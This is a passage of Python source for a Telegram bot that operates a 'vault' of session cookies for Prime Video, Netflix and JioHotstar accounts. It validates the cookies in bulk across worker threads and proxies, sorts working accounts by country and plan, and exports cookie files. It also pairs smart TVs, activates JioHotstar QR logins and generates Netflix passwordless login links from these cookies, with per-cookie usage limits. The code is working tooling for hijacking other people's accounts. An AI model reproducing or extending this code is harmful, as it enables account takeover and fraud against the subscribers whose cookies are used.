    label = {"amzn": "PrimeVideo", "nflx": "Netflix", "jhs": "JioHotstar"}.get(service, service)
    if service == "amzn":
        prompt = f"🔗 Activate on TV — {label}\ncookie: {path.name}\n\nSend the 6-char TV code now (2 min)."
    else:
        prompt = f"🔗 Activate on TV — {label}\ncookie: {path.name}\n\nSend the 8-digit Netflix TV code now (2 min)."
    tg_edit(chat_id, msg_id, prompt, reply_markup=kb_back(f"a:{service}:{file_hash}"))

def handle_pending_code(chat_id, text, reply_to=None):
    pending = _pending_get(chat_id)
    if not pending: return False
    service = pending["service"]; file_hash = pending["hash"]
    _pending_clear(chat_id)
    path = _find_hit_file(service, file_hash)
    if not path:
        tg_send(chat_id, "❌ cookie vanished — activation aborted", reply_to=reply_to); return True
    if service == "amzn":
        code = re.sub(r"[^A-Za-z0-9]", "", text).upper()
        if len(code) != 6:
            tg_send(chat_id, f"❌ not 6 alphanumeric chars. Aborted.", reply_to=reply_to); return True
        ack_id = tg_ack(chat_id, f"🔎 activating {path.name} with code {code}…", reply_to=reply_to)
        try:
            jar, raw = load_cookie_file(str(path))
            det = fetch_subscription_details(jar)
            res = pair_smart_tv(jar, code)
        except Exception as e:
            tg_edit(chat_id, ack_id, f"❌ activation error: {e}"); return True
        if res.get("success"):
            STATS["logins"] += 1; STATS["ok"] += 1
            tg_edit(chat_id, ack_id, f"✅ TV ACTIVATED\ncookie: {path.name}\ncountry: {det.get('country','?')}\nplan: {det.get('plan','?')}")
        else:
            STATS["logins"] += 1; STATS["bad_code"] += 1
            tg_edit(chat_id, ack_id, f"❌ activation failed\ncode: {code}\nerror: {res.get('error','?')}")
    else:
        code = re.sub(r"\D", "", text)
        if len(code) != 8:
            tg_send(chat_id, f"❌ not 8 digits. Aborted.", reply_to=reply_to); return True
        ack_id = tg_ack(chat_id, f"🔎 activating {path.name} with code {code}…", reply_to=reply_to)
        try:
            raw = path.read_text(encoding="utf-8", errors="ignore")
            ck = nf_extract_dict(raw)
            if not ck: tg_edit(chat_id, ack_id, "❌ cookie parse failed"); return True
            info = nf_check_account(ck)
            session = Session(ck)
            res = nf_activate_tv2(session, code)
            res["country"] = (info or {}).get("country", "?")
            res["plan"] = (info or {}).get("plan") or "unknown"
        except Exception as e:
            tg_edit(chat_id, ack_id, f"❌ activation error: {e}"); return True
        if res.get("success"):
            STATS["logins"] += 1; STATS["ok"] += 1
            extra = f"\n📋 {res['note']}" if res.get("note") else ""
            tg_edit(chat_id, ack_id, f"✅ TV ACTIVATED\ncookie: {path.name}\ncountry: {res.get('country','?')}\nplan: {res.get('plan','?')}{extra}")
        else:
            STATS["logins"] += 1; STATS["bad_code"] += 1
            tg_edit(chat_id, ack_id, f"❌ activation failed\ncode: {code}\nerror: {res.get('error','?')}")
    return True


# ===========================================================================
# /jhs + QR photo + /jhsrefresh + /jhsproxy
# ===========================================================================
def handle_jhs(chat_id, reply_to=None):
    if jhs_hits_count() == 0:
        staging = jhs_list_staging_files()
        if staging:
            tg_send(chat_id, f"🔥 hits/jhs empty but vault/cookie/jhs has {len(staging)} file(s).\nrunning promote sweep…", reply_to=reply_to)
            threading.Thread(target=_promote_pass, args=("jhs",), name="jhs-promote", daemon=True).start()
            return
        tg_send(chat_id, "😔 no JHS cookies.\nDrop some in vault/cookie/jhs and run /jhsrefresh", reply_to=reply_to); return
    _qr_pending_set(chat_id)
    avail = sum(1 for f in _hits_files("jhs") if _jhs_get_usage(f.name) < JHS_COOKIE_USAGE_LIMIT)
    ack_id = tg_ack(chat_id,
        f"🔥 JioHotstar QR Login\n\nhits/jhs: {jhs_hits_count()} cookies\n"
        f"available (<{JHS_COOKIE_USAGE_LIMIT} uses): {avail}\n"
        f"JHS proxies: {_jhs_proxy_count()} (age {_jhs_proxies_age()})\n\n"
        f"📸 Send the QR code image now (3 min).", reply_to=reply_to)

def handle_jhs_photo(chat_id, photos, reply_to=None):
    STATS["jhs_qr_scans"] += 1; _qr_pending_clear(chat_id)
    ack_id = tg_ack(chat_id, "🔍 downloading QR image…", reply_to=reply_to)
    largest = photos[-1]; file_id = largest.get("file_id")
    if not file_id: tg_edit(chat_id, ack_id, "❌ no file_id on photo"); return
    image_bytes = _fetch_tg_file_bytes(file_id, timeout=30)
    if not image_bytes: tg_edit(chat_id, ack_id, "❌ failed to download photo"); return
    tg_edit(chat_id, ack_id, "🔍 scanning QR code…")
    qr_data = jhs_scan_qr(image_bytes)
    if not qr_data:
        tg_edit(chat_id, ack_id, "❌ no QR code found\ntry /jhs + a clearer photo"); return
    if "hotstar.com" not in qr_data.lower():
        tg_edit(chat_id, ack_id, f"❌ not a JioHotstar QR\nfound: {qr_data[:80]}"); return
    tg_edit(chat_id, ack_id, "✅ QR scanned — finding a JHS cookie…")
    path, ck, name = jhs_pick_available_cookie()
    if not path: tg_edit(chat_id, ack_id, f"❌ no usable JHS cookie\n{name}"); return
    usage = _jhs_get_usage(path.name)
    tg_edit(chat_id, ack_id, f"✅ picked: {name}\ncookie: {path.name}\nusage: {usage}/{JHS_COOKIE_USAGE_LIMIT}\n🔄 activating…")
    STATS["jhs_activations"] += 1
    success, msg = jhs_activate_qr(qr_data, ck)
    qr_id = "N/A"
    if "qr_code=" in qr_data:
        try: qr_id = qr_data.split("qr_code=")[1].split("&")[0]
        except Exception: pass
    if success:
        new_usage = _jhs_increment_usage(path.name)
        STATS["jhs_success"] += 1
        deleted_note = ""
        if new_usage >= JHS_COOKIE_USAGE_LIMIT:
            try:
                path.unlink(); _jhs_clear_usage(path.name); _meta_remove("jhs", path.name)
                STATS["jhs_cookies_deleted"] += 1
                deleted_note = f"\n🗑 cookie auto-deleted ({JHS_COOKIE_USAGE_LIMIT}/{JHS_COOKIE_USAGE_LIMIT})"
            except Exception as e: log.warning(f"jhs cookie delete: {e}")
        tg_edit(chat_id, ack_id, f"🎉 JioHotstar Activation Successful\n\n👤 Account: {name}\n📄 cookie: {path.name}\n📊 usage: {new_usage}/{JHS_COOKIE_USAGE_LIMIT}\n🆔 QR ID: {qr_id[:40]}\n📋 resp: {msg}{deleted_note}")
    else:
        STATS["jhs_fail"] += 1
        tg_edit(chat_id, ack_id, f"❌ JHS Activation Failed\n\n👤 Account: {name}\n📄 cookie: {path.name}\n🆔 QR ID: {qr_id[:40]}\n📋 error: {msg}")

def handle_jhsrefresh(chat_id, user_id, reply_to=None):
    if not is_privileged(user_id): tg_send(chat_id, "🚫 not authorized", reply_to=reply_to); return
    staging = jhs_list_staging_files()
    if not staging: tg_send(chat_id, "🔥 vault/cookie/jhs is empty.", reply_to=reply_to); return
    ack_id = tg_ack(chat_id, f"🔥 forcing JHS promote sweep on {len(staging)} staging file(s)…", reply_to=reply_to)
    _fetch_jhs_proxies(force=True)
    t0 = time.time(); promoted = _promote_pass("jhs"); elapsed = time.time() - t0
    hits_n = jhs_hits_count()
    tg_edit(chat_id, ack_id, f"🔥 JHS Promote Sweep Complete\n\n⏱ {elapsed:.1f}s\n➕ promoted: {promoted}\n📦 hits/jhs: {hits_n}\n➖ dropped: {len(staging) - promoted}")

def handle_jhsproxy(chat_id, user_id, reply_to=None):
    if not is_privileged(user_id): tg_send(chat_id, "🚫 not authorized", reply_to=reply_to); return
    ack_id = tg_ack(chat_id, "🌐 refreshing JHS proxy pool…", reply_to=reply_to)
    old_count = _jhs_proxy_count(); _fetch_jhs_proxies(force=True); new_count = _jhs_proxy_count()
    tg_edit(chat_id, ack_id, f"🌐 JHS Proxy Pool Refreshed\n\nbefore: {old_count}\nafter: {new_count}\nage: {_jhs_proxies_age()}")

def handle_primecheck_cmd(chat_id, args, user_id, reply_to=None, edit_msg_id=None):
    if not is_privileged(user_id): tg_send(chat_id, "🚫 not authorized", reply_to=reply_to); return
    folder = "vault/cookie/amzn"; threads = 30
    if args:
        if args[0].lower() in ("amzn", "vault", "v"): folder = "vault/cookie/amzn"
        elif args[0].lower() in ("hits", "h"): folder = "Prime Cookies Hit"
        else: folder = args[0]
        if len(args) > 1 and args[1].isdigit(): threads = max(1, min(100, int(args[1])))
    if not Path(folder).exists():
        msg = f"❌ folder not found: {folder}"
        if edit_msg_id: tg_edit(chat_id, edit_msg_id, msg, reply_markup=kb_back("mn"))
        else: tg_send(chat_id, msg, reply_to=reply_to)
        return
    if edit_msg_id:
        tg_edit(chat_id, edit_msg_id, f"🎬 running prime_checker.py on {folder} ({threads} threads)…")
        msg_id = edit_msg_id
    else: msg_id = tg_ack(chat_id, f"🎬 running prime_checker.py on {folder} ({threads} threads)…", reply_to=reply_to)
    result = run_prime_checker(folder, threads)
    if not result.get("ok"):
        body = f"❌ prime check failed\nerror: {result.get('error','?')}"
        if result.get("stderr"): body += f"\nstderr: {result['stderr']}"
        tg_edit(chat_id, msg_id, body, reply_markup=kb_back("mn")); return
    lines = ["🎬 Prime Check Complete", "", f"📁 folder: {folder}", f"🧵 threads: {threads}",
             f"📊 total: {result.get('total',0)} | valid: {result.get('valid',0)} | invalid: {result.get('invalid',0)}",
             f"📂 output: Prime Cookies Hit/", "", "── stdout (tail) ──", result.get("stdout", "")[-1500:]]
    tg_edit(chat_id, msg_id, "\n".join(lines), reply_markup=kb_back("mn"))

def handle_check(chat_id, args, user_id, reply_to=None, edit_msg_id=None):
    if not is_privileged(user_id): tg_send(chat_id, "🚫 not authorized", reply_to=reply_to); return
    kind = "all"
    if args and args[0].lower() in ("amzn", "nflx", "jhs", "all"): kind = args[0].lower()
    a_staging = len(list(VAULT_DIR.glob("*.txt"))) if VAULT_DIR.exists() else 0
    n_staging = len(nf_list_staging_files()); j_staging = len(jhs_list_staging_files())
    a_hits = amzn_hits_count(); n_hits = nf_hits_count(); j_hits = jhs_hits_count()
    if kind == "all": total_staging = a_staging + n_staging + j_staging
    elif kind == "amzn": total_staging = a_staging
    elif kind == "nflx": total_staging = n_staging
    elif kind == "jhs": total_staging = j_staging
    else: total_staging = 0
    if total_staging == 0 and kind != "all":
        hits_n = {"amzn": a_hits, "nflx": n_hits, "jhs": j_hits}[kind]
        msg = f"📊 {kind}: staging empty (hits: {hits_n})"
        if edit_msg_id: tg_edit(chat_id, edit_msg_id, msg, reply_markup=kb_back("mn"))
        else: tg_send(chat_id, msg, reply_to=reply_to)
        return
    if edit_msg_id:
        tg_edit(chat_id, edit_msg_id, f"🔎 force promote sweep [{kind}] — {CHECK_WORKERS} workers…")
        msg_id = edit_msg_id
    else: msg_id = tg_ack(chat_id, f"🔎 force promote sweep [{kind}] — {CHECK_WORKERS} workers…", reply_to=reply_to)
    t0 = time.time()
    services = ["jhs", "amzn", "nflx"] if kind == "all" else [kind]
    promoted_total = 0
    for s in services:
        try: promoted_total += _promote_pass(s)
        except Exception as e: log.warning(f"check {s}: {e}")
    elapsed = time.time() - t0
    staging_counts = {"amzn": a_staging, "nflx": n_staging, "jhs": j_staging}
    lines = [f"📊 PROMOTE SWEEP — {kind}", "", f"⏱ {elapsed:.1f}s @ {CHECK_WORKERS} workers",
             f"promoted: {promoted_total} new HIT(s) → hits/", f"totals: promoted={STATS['promoted']} dropped={STATS['dropped']}", ""]
    for s in services:
        items = _meta_get(s)
        label = {"amzn": "PrimeVideo", "nflx": "Netflix", "jhs": "JioHotstar"}[s]
        staging_n = staging_counts.get(s, 0)
        lines.append(f"=== {label} (hits: {len(items)}, staging: {staging_n}) ===")
        for h in items[:20]: lines.append(f"• {h.get('user','?')} — {h.get('country','?')} — {h.get('plan','?')}")
        if len(items) > 20: lines.append(f"… +{len(items)-20} more")
        lines.append("")
    tg_edit(chat_id, msg_id, "\n".join(lines), reply_markup=kb_back("mn"))

def handle_health(chat_id, user_id, reply_to=None, edit_msg_id=None):
    if not is_privileged(user_id): tg_send(chat_id, "🚫 not authorized", reply_to=reply_to); return
    if edit_msg_id:
        tg_edit(chat_id, edit_msg_id, "⏳ probing…")
        tg_edit(chat_id, edit_msg_id, format_health(run_health()), reply_markup=kb_back("mn"))
    else:
        ack_id = tg_ack(chat_id, "⏳ probing…", reply_to=reply_to)
        tg_edit(chat_id, ack_id, format_health(run_health()))

def handle_files(chat_id, user_id, reply_to=None):
    if not is_privileged(user_id): tg_send(chat_id, "🚫 not authorized", reply_to=reply_to); return
    amzn_hits = _hits_files("amzn"); nf_hits = _hits_files("nflx"); jhs_hits = _hits_files("jhs")
    amzn_stg = sorted(VAULT_DIR.glob("*.txt")) if VAULT_DIR.exists() else []
    nf_stg = nf_list_staging_files(); jhs_stg = jhs_list_staging_files()
    lines = ["📁 vaults (v8.1)", "",
             f"hits/  amzn: {len(amzn_hits)} (Prime Cookies Hit/)",
             f"hits/  nflx: {len(nf_hits)} (Netflix Cookies Hit/)",
             f"hits/  jhs : {len(jhs_hits)}",
             f"staging amzn: {len(amzn_stg)}", f"staging nflx: {len(nf_stg)}", f"staging jhs : {len(jhs_stg)}",
             f"JHS proxies: {_jhs_proxy_count()} (age {_jhs_proxies_age()})",
             f"workers: {CHECK_WORKERS} (max-VPS)", f"RAR support: {'✓' if _HAS_RARFILE else '✗ (subprocess fallback)'}", ""]
    lines.append("Netflix plan breakdown (Free removed):")
    for plan_key, label in NFLX_PLAN_LABELS.items():
        lines.append(f"  📦 {label}: {nf_hits_count_by_plan(plan_key)}")
    tg_send(chat_id, "\n".join(lines), reply_to=reply_to)

def handle_stats(chat_id, user_id, reply_to=None, edit_msg_id=None):
    if not is_privileged(user_id): tg_send(chat_id, "🚫 not authorized", reply_to=reply_to); return
    amzn_items = _meta_get("amzn"); nflx_items = _meta_get("nflx"); jhs_items = _meta_get("jhs")
    a_staging = len(list(VAULT_DIR.glob("*.txt"))) if VAULT_DIR.exists() else 0
    n_staging = len(nf_list_staging_files()); j_staging = len(jhs_list_staging_files())
    if edit_msg_id: tg_edit(chat_id, edit_msg_id, "📊 reading hits/_meta.json…"); msg_id = edit_msg_id
    else: msg_id = tg_ack(chat_id, "📊 reading hits/_meta.json…", reply_to=reply_to)
    total_working = len(amzn_items) + len(nflx_items) + len(jhs_items)
    lines = ["📊 STATS — working accounts only", "",
             f"hits/   amzn: {len(amzn_items)} (Prime Cookies Hit/)",
             f"hits/   nflx: {len(nflx_items)} (Netflix Cookies Hit/)",
             f"hits/   jhs : {len(jhs_items)}",
             f"staging amzn: {a_staging}", f"staging nflx: {n_staging}", f"staging jhs : {j_staging}",
             f"total   working: {total_working}", f"JHS proxies: {_jhs_proxy_count()} (age {_jhs_proxies_age()})",
             f"workers: {CHECK_WORKERS} (max-VPS)", "", "Netflix plan breakdown (Free removed):"]
    for plan_key, label in NFLX_PLAN_LABELS.items():
        lines.append(f"  📦 {label}: {nf_hits_count_by_plan(plan_key)}")
    lines += ["", f"promote totals: +{STATS['promoted']} promoted, -{STATS['dropped']} dropped",
              f"prime checks: {STATS['prime_checks']} checked, {STATS['prime_hits']} hits",
              f"nf checks: {STATS['nfcheck_runs']} runs, {STATS['nfcheck_hits']} hits",
              f"jhs: {STATS['jhs_qr_scans']} scans | {STATS['jhs_activations']} attempts | ✅ {STATS['jhs_success']} | ❌ {STATS['jhs_fail']}",
              f"nftoken: {STATS['nftoken_gens']} gen | ✅ {STATS['nftoken_ok']} | ❌ {STATS['nftoken_fail']}",
              f"cookie exports: {STATS['cookie_exports']} (zip) | {STATS['single_cookie_exports']} (single)",
              f"country proxy fetches: {STATS['country_proxy_fetches']}",
              f"logins: {STATS['logins']} | ✅ {STATS['ok']} | ❌ {STATS['fail']} | 🚫 {STATS['bad_code']}"]
    tg_edit(chat_id, msg_id, "\n".join(lines), reply_markup=kb_back("mn"))

def handle_menu(chat_id, user_id, reply_to=None):
    priv = is_privileged(user_id)
    text = (f"👋 Hey {user_display(user_id)}!\n\n🎬 Dual Vault Bot v8.1\n"
            f"📺 PrimeVideo (Prime Cookies Hit/) + 🎬 Netflix (Netflix Cookies Hit/) + 🔥 JioHotstar\n"
            f"VPS max-adopt: {CHECK_WORKERS} workers\n\n"
            f"🔒 {'privileged ✓' if priv else 'guest'}\n\nTap a button to explore:")
    tg_send(chat_id, text, reply_to=reply_to, reply_markup=kb_main(user_id))

def handle_start(chat_id, user_id, reply_to=None): handle_menu(chat_id, user_id, reply_to)

def handle_browse_cmd(chat_id, user_id, reply_to=None):
    tg_send(chat_id, "🔍 Browse Hits\n\nTap a service:", reply_to=reply_to, reply_markup=kb_browse())


# ===========================================================================
# v8.1: Get NFToken from a SELECTED Netflix hit cookie (callback nft:<hash>)
# ===========================================================================
def handle_nftoken_from_selection(chat_id, msg_id, file_hash, user_id, reply_to=None):
    """v8.1: Generate NFToken from a specific NFLX hit cookie selected via Browse."""
    STATS["nftoken_gens"] += 1
    path = _find_hit_file("nflx", file_hash)
    if not path or not path.exists():
        tg_edit(chat_id, msg_id, "❌ cookie file vanished\nrefresh via /browse",
                reply_markup=kb_back("b:nflx")); return
    try: raw = path.read_text(encoding="utf-8", errors="ignore")
    except Exception as e:
        tg_edit(chat_id, msg_id, f"❌ read error: {e}", reply_markup=kb_back("b:nflx")); return
    ck = nf_extract_dict(raw)
    if not ck or "NetflixId" not in ck:
        tg_edit(chat_id, msg_id, "❌ cookie missing NetflixId (corrupt?)",
                reply_markup=kb_back("b:nflx")); return
    tg_edit(chat_id, msg_id, f"🔑 generating NFToken from {path.name}…")
    tok_data = nf_get_nftoken(ck, timeout=10)
    if not tok_data or not tok_data.get("token"):
        STATS["nftoken_fail"] += 1
        tg_edit(chat_id, msg_id,
                "❌ NFToken generation failed\n(this account's cookie may be expired)",
                reply_markup=kb_back("b:nflx")); return
    token = tok_data["token"]
    STATS["nftoken_ok"] += 1
    mobile_link = f"https://netflix.com/unsupported?nftoken={token}"
    info = nf_check_account(ck, timeout=8) or {}
    country = info.get("country", "?"); plan = info.get("plan", "?")
    email = info.get("email") or info.get("name") or path.stem
    expires = tok_data.get("expires")
    lines = [f"🔑 Netflix NFToken — Mobile Login (selected)",
             f"📄 source: {path.name}", "",
             f"👤 Account: {email}",
             f"🌍 Country: {country}",
             f"📦 Plan: {plan}",
             "",
             "📱 Mobile Login Link:",
             mobile_link]
    if expires: lines.append(f"\n⏳ Token expires: {expires}")
    lines.append("\nOpen the link on a phone/browser to log in without password.")
    # keep Back to account detail button
    items = _meta_get("nflx")
    match = None
    for it in items:
        if _acct_hash(it["file"]) == file_hash: match = it; break
    cc = (match.get("country") if match else "??") or "??"
    tg_edit(chat_id, msg_id, "\n".join(lines), reply_markup=kb_back(f"a:nflx:{file_hash}"))



# ===========================================================================
# Callback dispatcher
# ===========================================================================
def handle_callback(cq):
    data = cq.get("data") or ""; cb_id = cq.get("id")
    msg = cq.get("message") or {}
    chat_id = (msg.get("chat") or {}).get("id"); msg_id = msg.get("message_id")
    user_id = (cq.get("from") or {}).get("id")
    tg_answer_cb(cb_id)
    if not chat_id or not msg_id: return
    try:
        if data == "mn": show_main_menu(chat_id, msg_id, user_id)
        elif data == "br": show_browse(chat_id, msg_id, user_id)
        elif data == "help": show_help(chat_id, msg_id)
        elif data == "pc": show_primecheck_menu(chat_id, msg_id)
        elif data == "rf":
            if is_privileged(user_id):
                show_main_menu(chat_id, msg_id, user_id)
                _promote_pass("jhs"); _promote_pass("amzn"); _promote_pass("nflx")
                show_browse(chat_id, msg_id, user_id)
            else: show_browse(chat_id, msg_id, user_id)
        elif data == "stats": handle_stats(chat_id, user_id, edit_msg_id=msg_id)
        elif data == "health": handle_health(chat_id, user_id, edit_msg_id=msg_id)
        elif data == "noop": pass
        elif data.startswith("gc:"):
            parts = data.split(":", 2)
            if len(parts) == 3 and parts[1] in ("amzn", "nflx", "jhs"):
                handle_get_cookie(chat_id, msg_id, parts[1], parts[2], user_id)
        elif data.startswith("ex:"):
            svc = data[3:]
            if svc in ("amzn", "nflx", "jhs"): handle_cookie_export(chat_id, svc, user_id)
        elif data.startswith("pg:"):
            parts = data.split(":", 3)
            if len(parts) == 4 and parts[1] in ("amzn", "nflx", "jhs"):
                page = int(parts[3]) if parts[3].isdigit() else 0
                show_accounts(chat_id, msg_id, parts[1], parts[2], page)
        elif data.startswith("np:"):
            plan_key = data[3:]
            if plan_key in NFLX_PLAN_DIRS: show_accounts_by_plan(chat_id, msg_id, plan_key, page=0)
        elif data.startswith("npp:"):
            parts = data.split(":", 2)
            if len(parts) == 3:
                plan_key = parts[1]; page = int(parts[2]) if parts[2].isdigit() else 0
                if plan_key in NFLX_PLAN_DIRS: show_accounts_by_plan(chat_id, msg_id, plan_key, page)
        elif data.startswith("pc:"):
            if not is_privileged(user_id):
                tg_edit(chat_id, msg_id, "🚫 not authorized", reply_markup=kb_back("mn")); return
            target = data[3:]
            if target == "amzn": handle_primecheck_cmd(chat_id, ["amzn"], user_id, edit_msg_id=msg_id)
            elif target == "hits": handle_primecheck_cmd(chat_id, ["hits"], user_id, edit_msg_id=msg_id)
        elif data.startswith("act:"):
            parts = data.split(":", 2)
            if len(parts) == 3 and parts[1] in ("amzn", "nflx", "jhs"):
                handle_activate_request(chat_id, msg_id, parts[1], parts[2])
        elif data.startswith("nft:"):  # v8.1: NFToken from selected NFLX cookie
            h = data[4:]
            handle_nftoken_from_selection(chat_id, msg_id, h, user_id)
        elif data.startswith("b:"):
            # v8.1: NF now browses by country (same as AMZN), not by plan
            svc = data[2:]
            if svc in ("amzn", "nflx", "jhs"): show_countries(chat_id, msg_id, svc)
        elif data.startswith("c:"):
            parts = data.split(":", 2)
            if len(parts) == 3 and parts[1] in ("amzn", "nflx", "jhs"):
                show_accounts(chat_id, msg_id, parts[1], parts[2], page=0)
        elif data.startswith("a:"):
            parts = data.split(":", 2)
            if len(parts) == 3 and parts[1] in ("amzn", "nflx", "jhs"):
                show_account_detail(chat_id, msg_id, parts[1], parts[2], user_id)
        else: show_main_menu(chat_id, msg_id, user_id)
    except Exception as e:
        log.exception(f"cb {data}")
        try: tg_edit(chat_id, msg_id, f"❌ error: {e}", reply_markup=kb_back("mn"))
        except Exception: pass


# ===========================================================================
# Update dispatcher
# ===========================================================================
def dispatch(update):
    cq = update.get("callback_query")
    if cq: handle_callback(cq); return
    msg = update.get("message") or update.get("edited_message") or {}
    chat_id = (msg.get("chat") or {}).get("id"); message_id = msg.get("message_id")
    user_id = (msg.get("from") or {}).get("id")
    if not chat_id: return
    remember_user(msg.get("from"))
    doc = msg.get("document")
    if doc:
        try: handle_document(chat_id, doc, reply_to=message_id)
        except Exception as e: log.exception("doc"); tg_send(chat_id, f"❌ {e}", reply_to=message_id)
        return
    photos = msg.get("photo")
    if photos and _qr_pending_get(chat_id):
        try: handle_jhs_photo(chat_id, photos, reply_to=message_id)
        except Exception as e: log.exception("jhs photo"); tg_send(chat_id, f"❌ {e}", reply_to=message_id)
        return
    text = (msg.get("text") or "").strip()
    if not text: return
    if text.startswith("/"):
        parts = text.split(); cmd = parts[0].lower().split("@", 1)[0]; args = parts[1:]
    else:
        if handle_pending_code(chat_id, text, reply_to=message_id): return
        return
    if   cmd == "/start":            handle_start(chat_id, user_id, reply_to=message_id)
    elif cmd == "/menu":             handle_menu(chat_id, user_id, reply_to=message_id)
    elif cmd == "/browse":           handle_browse_cmd(chat_id, user_id, reply_to=message_id)
    elif cmd == "/amzn":             handle_amzn(chat_id, args, reply_to=message_id)
    elif cmd in ("/tv", "/nflx"):
        if cmd == "/nflx" and args and args[0].upper() == "TV": args = args[1:]
        handle_tv(chat_id, args, reply_to=message_id)
    elif cmd == "/jhs":              handle_jhs(chat_id, reply_to=message_id)
    elif cmd == "/nftoken":          handle_nftoken(chat_id, reply_to=message_id)
    elif cmd == "/nfcheck":          handle_nfcheck_cmd(chat_id, args, user_id, reply_to=message_id)
    elif cmd == "/nfcookie":         handle_cookie_export(chat_id, "nflx", user_id, reply_to=message_id)
    elif cmd == "/amzncookie":       handle_cookie_export(chat_id, "amzn", user_id, reply_to=message_id)
    elif cmd == "/jhscookie":        handle_cookie_export(chat_id, "jhs", user_id, reply_to=message_id)
    elif cmd == "/jhsrefresh":       handle_jhsrefresh(chat_id, user_id, reply_to=message_id)
    elif cmd == "/jhsproxy":         handle_jhsproxy(chat_id, user_id, reply_to=message_id)
    elif cmd == "/primecheck":       handle_primecheck_cmd(chat_id, args, user_id, reply_to=message_id)
    elif cmd == "/check":            handle_check(chat_id, args, user_id, reply_to=message_id)
    elif cmd in ("/health", "/status"): handle_health(chat_id, user_id, reply_to=message_id)
    elif cmd == "/files":            handle_files(chat_id, user_id, reply_to=message_id)
    elif cmd == "/stats":            handle_stats(chat_id, user_id, reply_to=message_id)
    else:                            tg_send(chat_id, f"unknown: {cmd}\nuse /menu", reply_to=message_id)

def bot_loop():
    global _shutdown
    offset = 0
    log.info("polling loop started")
    consecutive_errs = 0
    while not _shutdown:
        try:
            # v8.1: shorter poll timeout for instant response
            r = tg("getUpdates", timeout=POLL_TIMEOUT, offset=offset, retries=2)
            if not r.get("ok"):
                consecutive_errs += 1
                time.sleep(min(1 * consecutive_errs, 10)); continue
            consecutive_errs = 0
            for u in r.get("result", []):
                offset = u["update_id"] + 1
                if _shutdown: break
                _UPDATE_POOL.submit(dispatch, u)
        except KeyboardInterrupt:
            log.info("interrupted"); return
        except Exception as e:
            log.warning(f"poll: {e}"); time.sleep(1)
    log.info("loop exited")


# ===========================================================================
# Main — v8.1: max-VPS update pool (cpu*8), country proxies, NF browse by country
# ===========================================================================
def _cleanup_v80_legacy():
    """v8.1: remove leftover Crunchyroll Cookies Hit/ folder + Netflix Cookies Hit/Free/
    subfolder from v8.0 installations. Also drops any 'cr' and free-plan entries from
    the in-memory _META dict."""
    # 1) Delete 'Crunchyroll Cookies Hit/' if it exists
    legacy_cr = Path("Crunchyroll Cookies Hit")
    if legacy_cr.exists():
        try:
            shutil.rmtree(legacy_cr, ignore_errors=True)
            log.info("v8.1 cleanup: removed leftover 'Crunchyroll Cookies Hit/' (CR removed)")
        except Exception as e:
            log.warning(f"v8.1 cleanup: rmtree Crunchyroll Cookies Hit/: {e}")
    # 2) Delete 'Netflix Cookies Hit/Free/' if it exists (Free plan removed)
    legacy_nf_free = HITS_NFLX / "Free"
    if legacy_nf_free.exists():
        try:
            shutil.rmtree(legacy_nf_free, ignore_errors=True)
            log.info("v8.1 cleanup: removed leftover 'Netflix Cookies Hit/Free/' (Free plan removed)")
        except Exception as e:
            log.warning(f"v8.1 cleanup: rmtree Netflix Cookies Hit/Free/: {e}")
    # 3) Drop 'cr' service and free-plan entries from _META on load
    # (handled silently in _load_meta via dict reshaping that no longer includes 'cr')


def main():
    global CHECK_WORKERS, _CHECK_POOL, _UPDATE_POOL

    # v8.1: create Prime/NF/JHS Hit folders (CR removed)
    for d in (VAULT_DIR, NFLX_DIR, JHS_DIR, HITS_DIR, HITS_JHS, STATE_DIR, UPLOAD_DIR,
              EXPORT_DIR, COOKIE_EXPORT_DIR, HITS_AMZN, HITS_NFLX):
        d.mkdir(parents=True, exist_ok=True)
    for plan_dir in NFLX_PLAN_DIRS.values():
        plan_dir.mkdir(parents=True, exist_ok=True)

    # v8.1: clean up any leftover Crunchyroll Cookies Hit/ folder + Free subdir from v8.0
    _cleanup_v80_legacy()

    CHECK_WORKERS = _auto_detect_workers()
    _CHECK_POOL = ThreadPoolExecutor(max_workers=CHECK_WORKERS, thread_name_prefix="chk")
    # v8.0: update pool = cpu * 8 for instant message dispatch on 16-core VPS (was *4)
    cpu = os.cpu_count() or 4
    _UPDATE_POOL = ThreadPoolExecutor(max_workers=max(cpu * 8, 64), thread_name_prefix="upd")

    _fetch_jhs_proxies()
    _load_meta()
    threading.Thread(target=_promote_loop, name="promote", daemon=True).start()

    if not BOT_TOKEN:
        print("=" * 56)
        print("[!] BOT_TOKEN env var not set")
        print("    export BOT_TOKEN='123456:ABC-DEF...'")
        print("=" * 56)
        print(format_health(run_health()))
        print(f"\nprivileged: {sorted(PRIVILEGED_IDS)}")
        print(f"workers (auto-adopted): {CHECK_WORKERS}")
        print(f"update pool: {max(cpu * 8, 64)}")
        print(f"Prime Cookies Hit/: {amzn_hits_count()} files")
        print(f"Netflix Cookies Hit/: {nf_hits_count()} files")
        print(f"hits/jhs/: {jhs_hits_count()} files")
        print(f"JHS proxies: {_jhs_proxy_count()}")
        print(f"RAR support: {'✓' if _HAS_RARFILE else '✗ (subprocess fallback)'}")
        return 0

    log.info(f"privileged: {sorted(PRIVILEGED_IDS)}")
    log.info(f"Prime Cookies Hit/: {amzn_hits_count()} files")
    log.info(f"Netflix Cookies Hit/: {nf_hits_count()} files")
    log.info(f"hits/jhs/: {jhs_hits_count()} files")
    log.info(f"meta: {len(_META['amzn'])} amzn, {len(_META['nflx'])} nflx, {len(_META['jhs'])} jhs")
    log.info(f"transport: {'httpx' if HAS_HTTPX else 'stdlib'}")
    log.info(f"QR scanner: {'pyzbar (local)' if _HAS_PYZBAR else 'api.qrserver.com (fallback)'}")
    log.info(f"RAR support: {'✓' if _HAS_RARFILE else '✗ (subprocess fallback: unrar/bsdtar/7z)'}")
    log.info(f"JHS proxies: {_jhs_proxy_count()} (age {_jhs_proxies_age()})")
    log.info(f"check workers: {CHECK_WORKERS} (max-VPS, 16 threads/core)")
    log.info(f"update pool: {max(cpu * 8, 64)} (instant dispatch)")
    log.info(f"poll timeout: {POLL_TIMEOUT}s (instant response)")
    log.info(f"nf_checker: {'present' if NF_CHECKER_SCRIPT.exists() else 'MISSING'}")
    log.info(f"prime_checker: {'present' if PRIME_CHECKER_SCRIPT.exists() else 'MISSING'}")
    log.info("Netflix plan breakdown (Free removed):")
    for plan_key, label in NFLX_PLAN_LABELS.items():
        log.info(f"  📦 {label}: {nf_hits_count_by_plan(plan_key)}")

    tg_warmup()
    set_commands()
    bot_loop()
    return 0


if __name__ == "__main__":
    try: sys.exit(main())
    except KeyboardInterrupt: sys.exit(0)
    except Exception as e:
        print(f"[FATAL] {e}", file=sys.stderr); sys.exit(1)
